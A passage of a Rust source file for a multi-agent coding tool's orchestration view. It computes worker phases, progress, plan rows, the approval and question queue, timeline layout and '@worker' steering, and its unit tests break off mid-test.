//! What the orchestration view shows, worked out from the lead's session
//! without drawing anything: the workers' order and phase, how far each
//! got, the plan rows, the "Needs you" queue, the timeline's spans and
//! ticks, the graph's layout and the steer input's `@worker` addressing.

use std::{
    sync::Arc,
    time::{Duration, Instant},
};

use dove_agents::{Approval, BoardTask, MessageKind, PlanEntry, PlanStatus, Status, Subagent, TaskState};

use crate::agents::FlockMessage;

/// Where a worker is, in the order the list shows them: whoever needs you,
/// then the ones at work, then those waiting on others, then the finished.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Phase {
    NeedsYou,
    Working,
    /// Working, and the command it runs is a test run.
    Tests,
    /// Working, and waiting on other agents (`wait_agents`, `inbox`,
    /// `ask_agent`).
    Waiting,
    Starting,
    /// dove closed while it worked: it goes on when its session is resumed.
    Interrupted,
    Failed,
    Done,
}

impl Phase {
    /// The status pill's word, lower case as the frame draws pills.
    pub fn label(self) -> &'static str {
        match self {
            Phase::NeedsYou => "needs you",
            Phase::Working => "working",
            Phase::Tests => "tests",
            Phase::Waiting => "waiting",
            Phase::Starting => "starting",
            Phase::Interrupted => "interrupted",
            Phase::Failed => "failed",
            Phase::Done => "done",
        }
    }

    /// Still at it (its bar or span runs on).
    pub fn running(self) -> bool {
        !matches!(self, Phase::Interrupted | Phase::Failed | Phase::Done)
    }
}

/// The phase `agent` is in, from its status and its latest tool call.
pub(crate) fn phase(agent: &Subagent) -> Phase {
    match &agent.status {
        Status::NeedsYou => Phase::NeedsYou,
        Status::Failed(_) => Phase::Failed,
        Status::Interrupted => Phase::Interrupted,
        Status::Done | Status::Idle | Status::Exited => Phase::Done,
        Status::Starting => Phase::Starting,
        Status::Working => {
            let activity = agent.activity.as_deref().map(first_line).unwrap_or_default();
            if runs_tests(activity) {
                Phase::Tests
            } else if waits(activity) {
                Phase::Waiting
            } else {
                Phase::Working
            }
        }
    }
}

/// Whether a command title (`$ cargo test --test json`) runs tests.
fn runs_tests(activity: &str) -> bool {
    let Some(command) = activity.trim().strip_prefix("$ ") else {
        return false;
    };
    command
        .split_whitespace()
        .any(|word| matches!(word, "test" | "jest" | "vitest" | "pytest" | "ctest" | "nextest") || word.ends_with("/pytest"))
}

/// Whether a tool title says the agent waits for others.
fn waits(activity: &str) -> bool {
    let name = activity.trim().split(": ").next().unwrap_or_default();
    matches!(name, "wait_agents" | "inbox" | "ask_agent")
}

/// Who a waiting worker waits on: `wait_agents: queue` → `queue`.
pub(crate) fn waits_on(agent: &Subagent) -> Option<&str> {
    let activity = first_line(agent.activity.as_deref()?);
    let (name, subject) = activity.split_once(": ")?;
    matches!(name.trim(), "wait_agents" | "ask_agent").then(|| subject.trim().trim_start_matches('@')).filter(|subject| !subject.is_empty())
}

/// How a run's workers stand: at it, finished (done or stopped), cut off
/// by dove's closing (they go on with Resume), or failed.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub(crate) struct Tally {
    pub running: usize,
    pub finished: usize,
    pub interrupted: usize,
    pub failed: usize,
}

pub(crate) fn tally(subagents: &[Subagent]) -> Tally {
    let mut tally = Tally::default();
    for agent in subagents {
        match &agent.status {
            Status::Starting | Status::Working | Status::NeedsYou => tally.running += 1,
            Status::Done | Status::Idle | Status::Exited => tally.finished += 1,
            Status::Interrupted => tally.interrupted += 1,
            Status::Failed(_) => tally.failed += 1,
        }
    }
    tally
}

impl Tally {
    /// The Workers header: "4 running in parallel · 1 done · 2 interrupted".
    pub fn header(self) -> String {
        let total = self.running + self.finished + self.interrupted + self.failed;
        let mut parts = Vec::new();
        match (total, self.running) {
            (0, _) => parts.push("none yet".to_string()),
            (_, 0) => {}
            (_, 1) => parts.push("1 running".to_string()),
            (_, n) => parts.push(format!("{n} running in parallel")),
        }
        for (count, word) in [(self.finished, "done"), (self.interrupted, "interrupted"), (self.failed, "failed")] {
            if count > 0 {
                parts.push(format!("{count} {word}"));
            }
        }
        parts.join(" · ")
    }

    /// The lead's line once no worker runs: "All 3 workers finished",
    /// "Workers finished · 1 failed", "2 workers interrupted".
    pub fn settled(self) -> String {
        let failed = match self.failed {
            0 => String::new(),
            n => format!(" · {n} failed"),
        };
        match self.interrupted {
            0 if self.failed == 0 => format!("All {} workers finished", self.finished),
            0 => format!("Workers finished{failed}"),
            1 => format!("1 worker interrupted{failed}"),
            n => format!("{n} workers interrupted{failed}"),
        }
    }
}

/// The first non-empty line of `text`, trimmed.
pub(crate) fn first_line(text: &str) -> &str {
    text.lines().map(str::trim).find(|line| !line.is_empty()).unwrap_or("")
}

/// The list's order, as indices into `subagents`: by [`Phase`], then by
/// when each started (earliest first; unknown starts last), then as the
/// lead reported them. `started` gives an agent's start by its id.
pub(crate) fn list_order(subagents: &[Subagent], started: impl Fn(&str) -> Option<Instant>) -> Vec<usize> {
    let mut order: Vec<(Phase, Option<Instant>, usize)> =
        subagents.iter().enumerate().map(|(ix, agent)| (phase(agent), started(&agent.id), ix)).collect();
    order.sort_by(|a, b| {
        a.0.cmp(&b.0)
            .then_with(|| match (a.1, b.1) {
                (Some(a), Some(b)) => a.cmp(&b),
                (Some(_), None) => std::cmp::Ordering::Less,
                (None, Some(_)) => std::cmp::Ordering::Greater,
                (None, None) => std::cmp::Ordering::Equal,
            })
            .then(a.2.cmp(&b.2))
    });
    order.into_iter().map(|(_, _, ix)| ix).collect()
}

/// How far a worker got.
#[derive(Clone, Copy, Debug, PartialEq)]
pub(crate) enum Progress {
    /// A known fraction (0..=1): finished, or its board tasks.
    Fraction(f32),
    /// At work, with nothing to measure it by: the bar sweeps.
    Busy,
}

/// How far `agent` got: all the way when finished; else by the board tasks
/// it holds or finished (a claimed one counts half); else busy.
pub(crate) fn progress(agent: &Subagent, board: &[BoardTask]) -> Progress {
    let phase = phase(agent);
    if phase == Phase::Done {
        return Progress::Fraction(1.);
    }
    let mine = board
        .iter()
        .filter(|task| task.status != TaskState::Dropped)
        .filter(|task| task.claimed_by.as_deref() == Some(agent.name.as_str()));
    let (mut total, mut score) = (0usize, 0f32);
    for task in mine {
        total += 1;
        score += match task.status {
            TaskState::Done => 1.,
            TaskState::Claimed => 0.5,
            TaskState::Open | TaskState::Dropped => 0.,
        };
    }
    if total > 0 {
        return Progress::Fraction(score / total as f32);
    }
    match phase {
        Phase::Waiting | Phase::Starting | Phase::Interrupted | Phase::Failed => Progress::Fraction(0.),
        _ => Progress::Busy,
    }
}

/// A plan row's state, as its icon says.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum Step {
    Open,
    Doing,
    Done,
    Dropped,
}

/// One numbered row of the lead's plan.
#[derive(Clone, Debug, PartialEq)]
pub(crate) struct PlanRow {
    pub title: String,
    pub step: Step,
    /// The worker on it, for its avatar.
    pub worker: Option<Arc<str>>,
}

/// The lead's plan: the Flock board's tasks; without a board, the latest
/// plan (todo list) the lead keeps (enriched with live worker/reviewer
/// progress when the lead hasn't ticked steps yet); without either, a row per
/// worker with the task it was given.
pub(crate) fn plan_rows(board: &[BoardTask], plan: Option<&[PlanEntry]>, subagents: &[Subagent], lead_done: bool) -> Vec<PlanRow> {
    if !board.is_empty() {
        return board
            .iter()
            .map(|task| PlanRow {
                title: first_line(&task.title).to_string(),
                step: match task.status {
                    TaskState::Open => Step::Open,
                    TaskState::Claimed => Step::Doing,
                    TaskState::Done => Step::Done,
                    TaskState::Dropped => Step::Dropped,
                },
                worker: task.claimed_by.clone(),
            })
            .collect();
    }
    if let Some(entries) = plan.filter(|entries| !entries.is_empty()) {
        let mut rows: Vec<PlanRow> = entries
            .iter()
            .map(|entry| PlanRow {
                title: first_line(&entry.text).to_string(),
                step: match entry.status {
                    PlanStatus::Pending => Step::Open,
                    PlanStatus::InProgress => Step::Doing,
                    PlanStatus::Done => Step::Done,
                },
                worker: None,
            })
            .collect();
        apply_subagent_progress(&mut rows, subagents, lead_done);
        return rows;
    }
    subagents
        .iter()
        .map(|agent| PlanRow {
            title: first_line(&agent.task).to_string(),
            step: match phase(agent) {
                Phase::Done => Step::Done,
                Phase::Failed => Step::Dropped,
                Phase::Starting => Step::Open,
                _ => Step::Doing,
            },
            worker: Some(agent.name.as_str().into()),
        })
        .collect()
}

fn is_reviewer_agent(agent: &Subagent) -> bool {
    agent.agent.as_deref().is_some_and(|a| a.eq_ignore_ascii_case("reviewer")) || agent.name.to_ascii_lowercase().contains("review")
}

fn mentions_delegation(lower: &str) -> bool {
    ["delegate", "delegating", "spawn", "dispatch", "fan out", "fan-out", "split work", "split the work"]
        .iter()
        .any(|word| lower.contains(word))
}

fn mentions_review(lower: &str) -> bool {
    lower.contains("review") || lower.contains("audit")
}

fn mentions_fix_findings(lower: &str) -> bool {
    lower.contains("fix") || lower.contains("finding") || lower.contains("address") || lower.contains("apply")
}

fn mentions_post_delegate(lower: &str) -> bool {
    ["integrat", "merge", "verify", "test", "review", "audit", "polish", "finish"].iter().any(|word| lower.contains(word))
}

/// Reflect live worker and reviewer progress on `Item::Plan` rows when the
/// lead hasn't manually ticked them off yet.
fn apply_subagent_progress(rows: &mut [PlanRow], subagents: &[Subagent], lead_done: bool) {
    if subagents.is_empty() || rows.is_empty() {
        return;
    }
    let has_workers = subagents.iter().any(|agent| !is_reviewer_agent(agent));
    let reviewers: Vec<&Subagent> = subagents.iter().filter(|agent| is_reviewer_agent(agent)).collect();
    let mut done_before: Option<usize> = None;

    if has_workers && let Some(ix) = rows.iter().position(|row| mentions_delegation(&row.title.to_ascii_lowercase())) {
        done_before = Some(done_before.map_or(ix, |prev| prev.max(ix)));
        let lower = rows[ix].title.to_ascii_lowercase();
        if rows[ix].step != Step::Done && !mentions_post_delegate(&lower) {
            rows[ix].step = Step::Done;
        }
    }

    if !reviewers.is_empty()
        && let Some(ix) = rows.iter().rposition(|row| mentions_review(&row.title.to_ascii_lowercase()))
    {
        done_before = Some(done_before.map_or(ix, |prev| prev.max(ix)));
        let any_running = reviewers.iter().any(|agent| phase(agent).running());
        let all_done = reviewers.iter().all(|agent| phase(agent) == Phase::Done);
        if rows[ix].worker.is_none() {
            rows[ix].worker = reviewers.last().map(|agent| agent.name.as_str().into());
        }
        let lower = rows[ix].title.to_ascii_lowercase();
        if any_running {
            if rows[ix].step == Step::Open {
                rows[ix].step = Step::Doing;
            }
        } else if all_done && rows[ix].step != Step::Done {
            rows[ix].step = if mentions_fix_findings(&lower) && !lead_done { Step::Doing } else { Step::Done };
        }
    }

    if let Some(upto) = done_before {
        for row in &mut rows[..upto] {
            if matches!(row.step, Step::Open | Step::Doing) {
                row.step = Step::Done;
            }
        }
    }
}

/// An isolated worker's change kept for the user, as the queue orders it.
#[derive(Clone, Debug, PartialEq)]
pub(crate) struct Held {
    pub worker: Arc<str>,
    pub clean: bool,
}

/// One item of the "Needs you" queue.
#[derive(Clone, Debug, PartialEq)]
pub(crate) enum Need {
    /// An approval the lead's desk shows (a worker's is relayed, its title
    /// starting `[name] `).
    Approval { id: Arc<str>, worker: Option<Arc<str>> },
    /// A held change: ready to merge when `clean`, else it conflicts.
    Merge { worker: Arc<str>, clean: bool },
    /// A worker's `ask_agent` to the lead (or the user) nobody answered.
    Question { id: Arc<str>, from: Arc<str> },
}

impl Need {
    /// Stable across refreshes, for the row's element id and its motion.
    pub fn key(&self) -> String {
        match self {
            Need::Approval { id, .. } => format!("approval:{id}"),
            Need::Merge { worker, .. } => format!("merge:{worker}"),
            Need::Question { id, .. } => format!("question:{id}"),
        }
    }
}

/// `[bench] $ cmake --build` → (`Some("bench")`, `$ cmake --build`).
pub(crate) fn split_worker(title: &str) -> (Option<&str>, &str) {
    if let Some(rest) = title.strip_prefix('[')
        && let Some((name, rest)) = rest.split_once("] ")
        && !name.is_empty()
        && !name.contains(char::is_whitespace)
    {
        return (Some(name), rest);
    }
    (None, title)
}

/// What an approval asks, in the queue's words: a command to run, whole
/// (shown in mono), or its title and detail.
pub(crate) fn approval_text(title: &str, detail: Option<&str>) -> (String, Option<String>, bool) {
    let (_, rest) = split_worker(title);
    match crate::tasks::request_parts(title, detail).command.filter(|_| rest.starts_with("$ ")) {
        Some(command) => ("wants to run a command".into(), Some(command), true),
        None => (rest.to_string(), detail.map(str::to_string), false),
    }
}

/// The questions workers asked the lead (or the user) with `ask_agent`
/// that no answer replied to, oldest first.
pub(crate) fn open_questions<'a>(messages: &'a [FlockMessage], workers: &[&str]) -> Vec<&'a FlockMessage> {
    let is_worker = |name: &str| workers.iter().any(|worker| worker.eq_ignore_ascii_case(name));
    let answered = |id: &str| {
        messages.iter().any(|message| {
            message.kind == MessageKind::Answer
                && message.reply_to.as_deref().is_some_and(|reply| reply.trim_start_matches('#') == id.trim_start_matches('#'))
        })
    };
    messages
        .iter()
        .filter(|message| message.kind == MessageKind::Question)
        .filter(|message| is_worker(&message.from))
        .filter(|message| !message.to.starts_with('#') && !message.to.split(", ").any(is_worker))
        .filter(|message| !answered(&message.id))
        .collect()
}

/// The "Needs you" queue, in the frame's order: approvals (oldest first),
/// then the held changes (ready ones first, by worker), then questions
/// (oldest first). `workers` are the run's agents' names.
pub(crate) fn needs(approvals: &[&Approval], held: &[Held], messages: &[FlockMessage], workers: &[&str]) -> Vec<Need> {
    let mut out: Vec<Need> = approvals
        .iter()
        .map(|approval| Need::Approval { id: approval.id.clone(), worker: split_worker(&approval.title).0.map(Arc::from) })
        .collect();
    let mut merges: Vec<&Held> = held.iter().collect();
    merges.sort_by(|a, b| b.clean.cmp(&a.clean).then_with(|| a.worker.cmp(&b.worker)));
    out.extend(merges.into_iter().map(|held| Need::Merge { worker: held.worker.clone(), clean: held.clean }));
    out.extend(
        open_questions(messages, workers).into_iter().map(|message| Need::Question { id: message.id.clone(), from: message.from.clone() }),
    );
    out
}

/// The timeline's extent and each worker's bar, as fractions of it.
#[derive(Clone, Debug, PartialEq)]
pub(crate) struct Timeline {
    /// From the first start to now (anything running) or the last end.
    pub total: Duration,
    /// Per span given: where its bar starts and ends, 0..=1.
    pub bars: Vec<(f32, f32)>,
    /// Gridlines: where (0..=1) and how long into the run.
    pub ticks: Vec<(f32, Duration)>,
}

/// Lay out `spans` (each a start and, once finished, an end) on one axis
/// from the earliest start to `now` (while one runs) or the last end. A run
/// shorter than a second is drawn as a second, so bars never divide by 0.
pub(crate) fn timeline(spans: &[(Instant, Option<Instant>)], now: Instant) -> Timeline {
    let Some(origin) = spans.iter().map(|(start, _)| *start).min() else {
        return Timeline { total: Duration::ZERO, bars: Vec::new(), ticks: Vec::new() };
    };
    let end = if spans.iter().any(|(_, end)| end.is_none()) { now } else { spans.iter().filter_map(|(_, end)| *end).max().unwrap_or(now) };
    let total = end.saturating_duration_since(origin).max(Duration::from_secs(1));
    let at = |instant: Instant| (instant.saturating_duration_since(origin).as_secs_f32() / total.as_secs_f32()).clamp(0., 1.);
    let bars = spans.iter().map(|(start, finish)| (at(*start), at(finish.unwrap_or(now).max(*start)))).collect();
    let step = tick_step(total);
    let ticks =
        (0..).map(|n| step * n).take_while(|tick| *tick <= total).map(|tick| (tick.as_secs_f32() / total.as_secs_f32(), tick)).collect();
    Timeline { total, bars, ticks }
}

/// The gridline spacing for a run of `total`: the smallest round step that
/// leaves at most six intervals.
pub(crate) fn tick_step(total: Duration) -> Duration {
    const STEPS: [u64; 12] = [5, 10, 15, 30, 60, 120, 300, 600, 900, 1800, 3600, 7200];
    let secs = total.as_secs_f32();
    let step = STEPS.iter().copied().find(|step| secs / *step as f32 <= 6.).unwrap_or(*STEPS.last().unwrap_or(&3600));
    Duration::from_secs(step)
}

/// `0s`, `30s`, `1m`, `1m30`, `1h`, `1h05`: a gridline's label.
pub(crate) fn tick_label(duration: Duration) -> String {
    let secs = duration.as_secs();
    match secs {
        0..60 => format!("{secs}s"),
        60..3600 if secs.is_multiple_of(60) => format!("{}m", secs / 60),
        60..3600 => format!("{}m{:02}", secs / 60, secs % 60),
        _ if secs.is_multiple_of(3600) => format!("{}h", secs / 3600),
        _ => format!("{}h{:02}", secs / 3600, secs % 3600 / 60),
    }
}

/// `58s`, `3m02`, `1h05`, as the worker rows show how long one ran.
pub(crate) fn span_label(duration: Duration) -> String {
    let secs = duration.as_secs();
    match secs {
        0..60 => format!("{secs}s"),
        60..3600 => format!("{}m{:02}", secs / 60, secs % 60),
        _ => format!("{}h{:02}", secs / 3600, secs % 3600 / 60),
    }
}

/// `4m 12s`, `58s`, `1h 05m`: the working line's clock.
pub(crate) fn clock_label(duration: Duration) -> String {
    let secs = duration.as_secs();
    match secs {
        0..60 => format!("{secs}s"),
        60..3600 => format!("{}m {:02}s", secs / 60, secs % 60),
        _ => format!("{}h {:02}m", secs / 3600, secs % 3600 / 60),
    }
}

/// Where the graph's nodes go, in the canvas's coordinates.
#[derive(Clone, Debug, PartialEq)]
pub(crate) struct GraphLayout {
    /// Plan's top-left; its size is [`NODE_W`] × [`NODE_H`].
    pub plan: (f32, f32),
    /// Each card's top-left; its width is [`CARD_W`].
    pub cards: Vec<(f32, f32)>,
    pub judge: (f32, f32),
    pub merge: (f32, f32),
    /// The canvas's height.
    pub height: f32,
}

pub(crate) const NODE_W: f32 = 120.;
pub(crate) const NODE_H: f32 = 64.;
pub(crate) const CARD_W: f32 = 250.;
/// The frame's columns (Plan, the cards, Judge, Merge) at its 892px width.
const PLAN_X: f32 = 26.;
const CARDS_X: f32 = 200.;
const JUDGE_X: f32 = 520.;
const MERGE_X: f32 = 700.;
const FRAME_W: f32 = 892.;
const CARD_GAP: f32 = 8.;
const TOP: f32 = 6.;

/// Lay out the graph for cards of `heights` in a canvas `width` wide and at
/// least `min_height` tall: the frame's columns, centred when the canvas is
/// wider; the cards stacked; Plan, Judge and Merge level with the stack's
/// middle (or the canvas's, when the stack is shorter).
pub(crate) fn graph_layout(heights: &[f32], width: f32, min_height: f32) -> GraphLayout {
    let shift = ((width - FRAME_W) / 2.).max(0.);
    let mut y = TOP;
    let cards = heights
        .iter()
        .map(|height| {
            let at = (CARDS_X + shift, y);
            y += height + CARD_GAP;
            at
        })
        .collect::<Vec<_>>();
    let stack = if heights.is_empty() { 0. } else { y - CARD_GAP + TOP };
    let height = stack.max(min_height);
    let middle = height / 2. - NODE_H / 2.;
    GraphLayout { plan: (PLAN_X + shift, middle), cards, judge: (JUDGE_X + shift, middle), merge: (MERGE_X + shift, middle), height }
}

/// Where a steer goes.
#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) enum Steer {
    /// To every agent of the run.
    All(String),
    /// `@name text`: to one worker (its name as the run spells it).
    One(Arc<str>, String),
}

/// A message the user sent from the steer box, shown under the lead until
/// the run ends (the bus posts it as the lead, so the run's own messages
/// can't tell it apart).
#[derive(Clone, Debug, PartialEq)]
pub(crate) struct Steered {
    /// The worker's name, or `#flock` for every worker.
    pub to: Arc<str>,
    pub text: String,
    /// How many messages the run had when it was sent: its own comes after.
    pub since: usize,
    /// It went to a worker whose turn was over, which starts again with it
    /// rather than reading it on the bus.
    pub revives: bool,
    pub delivered: bool,
}

impl Steered {
    /// "You → @InterpReviewer", "You → all workers".
    pub fn heading(&self) -> String {
        if &*self.to == "#flock" { "You → all workers".into() } else { format!("You → @{}", self.to) }
    }
}

/// Whether `steered` reached its worker: its message is on the bus (after
/// `since`), or the finished worker it went to works again.
pub(crate) fn delivered(steered: &Steered, messages: &[FlockMessage], target_running: bool) -> bool {
    if steered.revives {
        return target_running;
    }
    let to = steered.to.trim_start_matches('@');
    messages.get(steered.since..).unwrap_or_default().iter().any(|message| {
        message.to.split(", ").any(|name| name.trim_start_matches('@').eq_ignore_ascii_case(to))
            && message.body.starts_with(steered.text.trim_end())
    })
}

/// Read the steer input: `@name rest` addresses worker `name` (any case;
/// `@name,` and `@name:` too) when it is one; anything else goes to all.
pub(crate) fn parse_steer(text: &str, workers: &[&str]) -> Steer {
    let text = text.trim();
    if let Some(rest) = text.strip_prefix('@') {
        let end = rest.find(|c: char| c.is_whitespace() || c == ',' || c == ':').unwrap_or(rest.len());
        let (name, body) = rest.split_at(end);
        if let Some(worker) = workers.iter().find(|worker| worker.eq_ignore_ascii_case(name)) {
            let body = body.trim_start_matches([',', ':']).trim();
            return Steer::One(Arc::from(*worker), body.to_string());
        }
    }
    Steer::All(text.to_string())
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::prelude::rust_2024::test;

    use dove_agents::{ApprovalKind, ApprovalOption, Usage};

    fn agent(name: &str, status: Status, activity: Option<&str>) -> Subagent {
        Subagent {
            id: format!("id-{name}").into(),
            name: name.into(),
            task: format!("do the {name} part\nwith details"),
            status,
            usage: Usage::default(),
            role: Some("task".into()),
            model: None,
            activity: activity.map(str::to_string),
            parent: None,
            agent: Some("worker".into()),
            node: None,
            isolated: false,
            ran_ms: None,
        }
    }

    fn task(id: &str, status: TaskState, by: Option<&str>) -> BoardTask {
        BoardTask { id: id.into(), title: format!("{id} title"), detail: None, status, claimed_by: by.map(Arc::from), note: None }
    }

    fn message(id: &str, from: &str, to: &str, kind: MessageKind, reply_to: Option<&str>) -> FlockMessage {
        FlockMessage {
            id: id.into(),
            from: from.into(),
            to: to.into(),
            body: format!("body of {id}"),
            kind,
            reply_to: reply_to.map(Arc::from),
        }
    }

    fn approval(id: &str, title: &str) -> Approval {
        Approval {
            id: id.into(),
            title: title.into(),
            detail: None,
            tool: None,
            request: None,
            expires_at: None,
            options: vec![ApprovalOption { id: "allow".into(), label: "Allow once".into(), kind: ApprovalKind::AllowOnce }],
        }
    }

    #[test]
    fn the_list_puts_whoever_needs_you_first_then_work_then_waits_then_the_finished() {
        let agents = vec![
            agent("docs", Status::Done, None),
            agent("bench", Status::Working, Some("wait_agents: queue")),
            agent("frame-graph", Status::Working, Some("$ cargo test --test graph")),
            agent("queue", Status::Working, Some("edit: render/queue.cpp")),
            agent("lint", Status::Failed("exit 1".into()), None),
            agent("ask", Status::NeedsYou, None),
        ];
        let base = Instant::now();
        let started = |id: &str| {
            let at = match id {
                "id-queue" => 1,
                "id-frame-graph" => 2,
                "id-bench" => 3,
                "id-docs" => 0,
                "id-ask" => 5,
                _ => return None,
            };
            Some(base + Duration::from_secs(at))
        };
        let names: Vec<&str> = list_order(&agents, started).into_iter().map(|ix| agents[ix].name.as_str()).collect();
        assert_eq!(names, ["ask", "queue", "frame-graph", "bench", "lint", "docs"]);
        // Same phase: the earlier start first, unknown starts last.
        let same = vec![agent("b", Status::Working, None), agent("a", Status::Working, None)];
        let order = list_order(&same, |id| (id == "id-a").then_some(base));
        assert_eq!(order, [1, 0]);
    }

    #[test]
    fn workers_cut_off_by_doves_closing_are_counted_as_interrupted_not_failed() {
        let cut = vec![agent("a", Status::Interrupted, None), agent("b", Status::Interrupted, None)];
        assert_eq!(tally(&cut), Tally { interrupted: 2, ..Tally::default() });
        assert_eq!(tally(&cut).header(), "2 interrupted");
        assert_eq!(tally(&cut).settled(), "2 workers interrupted");
        let mixed = vec![
            agent("a", Status::Interrupted, None),
            agent("b", Status::Failed("exit 1".into()), None),
            agent("c", Status::Done, None),
            agent("d", Status::Working, None),
            agent("e", Status::Idle, None),
        ];
        assert_eq!(tally(&mixed).header(), "1 running · 2 done · 1 interrupted · 1 failed");
        assert_eq!(Tally { running: 0, ..tally(&mixed) }.settled(), "1 worker interrupted · 1 failed");
        let ended = vec![agent("a", Status::Done, None), agent("b", Status::Failed("x".into()), None)];
        assert_eq!(tally(&ended).settled(), "Workers finished · 1 failed");
        assert_eq!(tally(&ended[..1]).settled(), "All 1 workers finished");
        assert_eq!(tally(&[]).header(), "none yet");
        let busy = vec![agent("a", Status::Working, None), agent("b", Status::Starting, None)];
        assert_eq!(tally(&busy).header(), "2 running in parallel");
    }

    #[test]
    fn phases_read_the_activity() {
        assert_eq!(phase(&agent("a", Status::Working, Some("$ npx vitest run"))), Phase::Tests);
        assert_eq!(phase(&agent("a", Status::Working, Some("inbox"))), Phase::Waiting);
        assert_eq!(phase(&agent("a", Status::Exited, None)), Phase::Done);
        // Cut off by dove's closing: its own phase, neither failed nor at work.
        let cut = phase(&agent("a", Status::Interrupted, Some("$ cargo test")));
        assert_eq!((cut, cut.label(), cut.running()), (Phase::Interrupted, "interrupted", false));
        assert_eq!(waits_on(&agent("a", Status::Working, Some("wait_agents: @queue"))), Some("queue"));
        assert_eq!(waits_on(&agent("a", Status::Working, Some("edit: a.rs"))), None);
    }

    #[test]
    fn progress_counts_the_workers_board_tasks() {
        let board = vec![
            task("T-1", TaskState::Done, Some("queue")),
            task("T-2", TaskState::Claimed, Some("queue")),
            task("T-3", TaskState::Dropped, Some("queue")),
            task("T-4", TaskState::Claimed, Some("bench")),
        ];
        assert_eq!(progress(&agent("queue", Status::Working, None), &board), Progress::Fraction(0.75));
        assert_eq!(progress(&agent("bench", Status::Working, None), &board), Progress::Fraction(0.5));
        assert_eq!(progress(&agent("docs", Status::Done, None), &board), Progress::Fraction(1.));
        assert_eq!(progress(&agent("free", Status::Working, None), &board), Progress::Busy);
        assert_eq!(progress(&agent("w", Status::Working, Some("inbox")), &board), Progress::Fraction(0.));
    }

    #[test]
    fn the_plan_is_the_board_else_the_todo_list_else_the_workers() {
        let board = vec![task("T-1", TaskState::Claimed, Some("queue")), task("T-2", TaskState::Done, None)];
        let rows = plan_rows(&board, None, &[], false);
        assert_eq!(rows[0], PlanRow { title: "T-1 title".into(), step: Step::Doing, worker: Some("queue".into()) });
        assert_eq!(rows[1].step, Step::Done);
        let todo = vec![PlanEntry { text: "Write it".into(), status: PlanStatus::InProgress }];
        assert_eq!(plan_rows(&[], Some(&todo), &[], false)[0].step, Step::Doing);
        let agents = vec![agent("queue", Status::Done, None)];
        let rows = plan_rows(&[], Some(&[]), &agents, false);
        assert_eq!(rows[0], PlanRow { title: "do the queue part".into(), step: Step::Done, worker: Some("queue".into()) });
    }

    #[test]
    fn plan_rows_tick_scaffold_delegate_and_reviewer_steps_from_live_subagents() {
        let plan = [
            PlanEntry { text: "Scaffold workspace and crate layout".into(), status: PlanStatus::InProgress },
            PlanEntry { text: "Delegate subsystems to parallel workers".into(), status: PlanStatus::Pending },
            PlanEntry { text: "Integrate modules and run full tests".into(), status: PlanStatus::Pending },
            PlanEntry { text: "Reviewer pass, fix findings".into(), status: PlanStatus::Pending },
        ];
        // Once workers are spawned, Scaffold and Delegate are already done.
        let workers = [agent("HudWorker", Status::Done, None), agent("PhysicsWorker", Status::Working, None)];
        let rows = plan_rows(&[], Some(&plan), &workers, false);
        assert_eq!(rows.iter().map(|r| r.step).collect::<Vec<_>>(), [Step::Done, Step::Done, Step::Open, Step::Open]);

        // Once the reviewer has finished and the lead is still applying findings,
        // steps 1-3 are done and step 4 shows in-progress (not empty).
        let mut with_reviewer = workers.to_vec();
        with_reviewer.push(Subagent { agent: Some("reviewer".into()), ..agent("Reviewer1", Status::Done, None) });
        let applying = plan_rows(&[], Some(&plan), &with_reviewer, false);
        assert_eq!(applying.iter().map(|r| r.step).collect::<Vec<_>>(), [Step::Done, Step::Done, Step::Done, Step::Doing]);
        assert_eq!(applying[3].worker.as_deref(), Some("Reviewer1"));

        // Once the lead finishes too, step 4 ticks to Done.
        let finished = plan_rows(&[], Some(&plan), &with_reviewer, true);
        assert_eq!(finished.iter().map(|r| r.step).collect::<Vec<_>>(), [Step::Done, Step::Done, Step::Done, Step::Done]);
    }

    #[test]
    fn needs_you_gathers_approvals_held_changes_then_open_questions() {
        let first = approval("a1", "[bench] $ cmake --build build/bench -j 16");
        let second = approval("a2", "Edit the config?");
        let held = vec![Held { worker: "zeta".into(), clean: false }, Held { worker: "docs".into(), clean: true }];
        let messages = vec![
            // Asked the lead, unanswered: queued.
            message("12", "frame-graph", "Flock", MessageKind::Question, None),
            // Asked the lead and answered.
            message("13", "queue", "Flock", MessageKind::Question, None),
            message("14", "Flock", "queue", MessageKind::Answer, Some("13")),
            // Between workers: theirs to settle.
            message("15", "bench", "queue", MessageKind::Question, None),
            // A plain message and a channel question don't ask anyone in particular.
            message("16", "docs", "Flock", MessageKind::Message, None),
            message("17", "docs", "#flock", MessageKind::Question, None),
            // The lead asking a worker.
            message("18", "Flock", "docs", MessageKind::Question, None),
        ];
        let workers = ["queue", "frame-graph", "bench", "docs", "zeta"];
        let queue = needs(&[&first, &second], &held, &messages, &workers);
        assert_eq!(
            queue,
            [
                Need::Approval { id: "a1".into(), worker: Some("bench".into()) },
                Need::Approval { id: "a2".into(), worker: None },
                Need::Merge { worker: "docs".into(), clean: true },
                Need::Merge { worker: "zeta".into(), clean: false },
                Need::Question { id: "12".into(), from: "frame-graph".into() },
            ]
        );
        assert_eq!(queue[2].key(), "merge:docs");
        // An answer that names the question as `#12` closes it too.
        let mut answered = messages.clone();
        answered.push(message("19", "Flock", "frame-graph", MessageKind::Answer, Some("#12")));
        assert!(open_questions(&answered, &workers).is_empty());
    }

    #[test]
    fn approvals_read_as_the_queue_words_them() {
        assert_eq!(split_worker("[bench] $ ls"), (Some("bench"), "$ ls"));
        assert_eq!(split_worker("[not a name] x"), (None, "[not a name] x"));
        assert_eq!(
            approval_text("[bench] $ cmake --build build", Some("ignored")),
            ("wants to run a command".to_string(), Some("cmake --build build".to_string()), true)
        );
        assert_eq!(approval_text("Delete a.txt?", Some("rm")), ("Delete a.txt?".to_string(), Some("rm".to_string()), false));
    }

    #[test]
    fn the_timeline_spans_the_run_and_running_bars_reach_now() {
        let origin = Instant::now();
        let at = |secs: u64| origin + Duration::from_secs(secs);
        let now = at(200);
        let spans = [(at(0), Some(at(100))), (at(50), None), (at(150), Some(at(150)))];
        let timeline = timeline(&spans, now);
        assert_eq!(timeline.total, Duration::from_secs(200));
        assert_eq!(timeline.bars, [(0., 0.5), (0.25, 1.), (0.75, 0.75)]);
        // 200s: a 60s step, 0s to 3m.
